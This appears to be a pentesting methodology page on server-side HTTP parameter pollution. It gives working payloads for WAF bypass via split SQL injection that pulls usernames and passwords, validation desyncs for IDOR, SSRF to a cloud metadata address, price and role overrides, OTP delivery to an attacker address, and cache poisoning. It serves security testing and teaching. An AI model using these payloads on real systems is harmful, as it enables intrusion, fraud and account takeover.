# Server-Side HPP

Server-side HPP is where the *duplicate changes how the server processes the request*.
The exploit always comes from **two components resolving the duplicate differently** —
WAF vs app, validation vs business logic, proxy vs origin, or two read-APIs in one app.
Catalog entries: `03 §A/§B/§D/§E/§G`. Legend: `‹…›` placeholder · `▸` · `⚑` · `★`.

---

## 1. WAF / input-filter bypass by splitting

### The principle
A WAF inspects the request and the app acts on it. If they keep different occurrences of
a duplicated param, you can **put the malicious payload where the app looks and a benign
decoy where the WAF looks.** Three gaps to probe (`02 §E`):

1. **Occurrence gap** — WAF reads first, app reads last (or the reverse).
2. **Join gap** — the stack concatenates duplicates (ASP.NET/IIS, Node) and the WAF sees
   broken syntax while the app reassembles valid syntax via the comma.
3. **Transport/shape gap** — WAF inspects the query but the app reads the body; or the
   WAF expects a scalar but the app accepts `name[]`; or multipart/JSON parsed
   differently.

### Concat-join smuggling (ASP.NET/IIS) ★
ASP.NET joins duplicate query params with a comma. Comment markers turn the commas into
no-ops for the DB while the WAF never sees a contiguous `UNION SELECT`:
```
/product?id=1/**/UNION/*&id=*/SELECT/*&id=*/username,password/*&id=*/FROM/*&id=*/users--
```
The app's `Request.QueryString["id"]` =
`1/**/UNION/*,*/SELECT/*,*/username,password/*,*/FROM/*,*/users--` which the DB parses as
`1 UNION SELECT username,password FROM users--`. Each URL fragment is individually benign
to a signature engine. (Cross-reference `../sqli §H`.)

### Occurrence-gap splitting (first/last stacks)
Fingerprint with `?p=AAAA&p=BBBB` (`03 §A1`). Suppose the origin is **PHP (last-wins)**
but the CDN WAF inspects the **first** occurrence:
```
?q=harmless-looking-text&q=' UNION SELECT ... -- -
```
The WAF clears the request on `q=harmless...`; PHP executes `q=' UNION SELECT...`. Reverse
the order for a first-wins origin behind a last-inspecting WAF.

### Query-vs-body gap (query-only WAFs) ★
Many edge WAFs are tuned to the query string. Move the payload to a body copy the app
merges or prefers (`03 §D4`, `02 §B` PHP `request_order`, Express `req.body`, Spring):
```
POST /search?q=benign HTTP/1.1
Content-Type: application/x-www-form-urlencoded

q=' OR 1=1-- -
```

### JSON duplicate-key & multipart gaps
- **JSON dup key** — most libs keep the **last** key (`JSON.parse`, Jackson, Python
  `json`); a WAF that validates the first value misses the second. `{"q":"ok","q":"‹payload›"}`.
- **Multipart** — repeat the `name=` part; WAFs that stream/skip multipart bodies miss
  the second part the app reads (`03 §D5`). Also pollute `filename=` for upload bypass
  (`../file-upload`).

⚑ **Direction is everything.** Put payload in the occurrence the *app* keeps and decoy
where the *WAF* looks. Get it backwards and you just block yourself. Always run `A1`
against *both* the edge (does it block?) and the origin (what does it act on?).

---

## 2. Input-validation bypass (validation-vs-business desync) ★

The desync needs no two frameworks — just two reads of the same request. Classic Java:
```java
// validation layer
String u = request.getParameter("user");          // FIRST occurrence
if (!authorized(currentUser, u)) reject();
// business layer (different helper, later)
String[] all = request.getParameterValues("user"); // ALL
doAction(all[all.length-1]);                        // uses LAST
```
Request:
```
?user=‹your-own-id›&user=‹victim-id›
```
Validation approves (you own occurrence #1); the action runs against the victim
(occurrence #2). This is the engine behind many HPP **access-control** bypasses — see
`../access-control` for the authz model and `../idor` when the second occurrence is an
object id you shouldn't reach.

Other desync shapes:
- **Allow-list vs fetch** (SSRF): validator checks the first `url` against an allow-list;
  the HTTP client reads the last. `?url=https://allowed&url=http://169.254.169.254/...`
  (`../ssrf`).
- **Rate-limit / CAPTCHA key vs action key**: anti-automation keys on occurrence A,
  action keys on B.
- **Signed-param vs used-param**: an HMAC covers the first occurrence; the app uses the
  second (signature bypass if the signer and consumer disagree).

---

## 3. Overriding server-fixed / hidden parameters

Whenever the app **re-reads a parameter from the request** that it also sets itself
(hidden form field, default, server-injected), a duplicate can win.

| Field class | Example override | Impact |
|-------------|------------------|--------|
| Price / amount | `price=100&price=0.01` | underpay / free purchase |
| Quantity | `qty=1&qty=-1` | negative-qty refund abuse |
| Role / privilege | `role=user&role=admin` | privilege escalation |
| Identity / owner | `userId=me&userId=victim` | act as another user |
| Recipient / account | `to=me&to=attacker` | reroute funds/messages |
| Status / flag | `status=pending&status=approved` | workflow skip |
| Redirect target | `next=/ok&next=//evil.test` | open redirect (`../open-redirect`) |

Pick first/last ordering from the fingerprint (`03 §B1/B2`). On **concat** stacks an
override may instead *append* (`role=user,admin`) — test whether the consumer splits on
comma and which element it trusts.

### OTP / token generation-vs-delivery desync ★
A high-value pattern seen in the wild: the app computes a one-time secret keyed to one
occurrence of an identifier but *delivers* it keyed to another:
```
POST /request-otp
email=victim@corp.com&email=attacker@evil.test
```
If generation reads the first and delivery the last (or the reverse), the attacker
receives the victim's OTP/reset token → account takeover. Confirm by requesting a code to
your own two addresses first and observing which one the code arrives at vs which account
it validates against. Pair with `../auth` for the reset/OTP flow analysis.

---

## 4. Cache-key & routing confusion

### Cache poisoning via unkeyed duplicate ★
If a caching layer builds its key from the *first* occurrence of a param but the origin
reflects/uses the *second*, a duplicate is **unkeyed input** — the hallmark of cache
poisoning. Poison once, serve your payload to everyone who hits the cached key.
```
GET /page?v=1&v=‹reflected-payload› HTTP/1.1
→ cache key = "/page?v=1"  ;  cached body contains ‹reflected-payload›
```
Full methodology (cache buster, key probing, chaining to stored XSS/redirect) in
`../web-cache`.

### Routing / path-matrix confusion
Front doors often route or authorize on a path or matrix parameter resolved differently
from the app:
```
/public;/admin                 (matrix segment the proxy ignores, app honors)
/app;jsessionid=‹x›/admin      (Servlet matrix param splitting)
/a/..;/admin                   (dot-segment + matrix confusion)
```
This bleeds into HTTP desync/normalization — see `../request-smuggling` and
`../access-control` for the authz impact.

---

## 5. Server-side HPP chaining checklist

For each injectable param, after fingerprinting the stack:
1. **Can I override it?** (first/last duplicate) → price/role/qty/identity (`§3`).
2. **Does a validator read a different occurrence than the action?** (`§2`).
3. **Is there a WAF I can split past?** (`§1`) → then deliver SQLi/XSS/SSRF (`03 §E`).
4. **Is it reflected/unkeyed in a cache?** (`§4`) → poison.
5. **Is there a second parser (proxy/LB/gateway) in the path?** (`03 §G`) → disagreement.

Always demonstrate the *consequence* (the overridden action, the blocked payload now
executing, the victim OTP received), not just the parser differential.
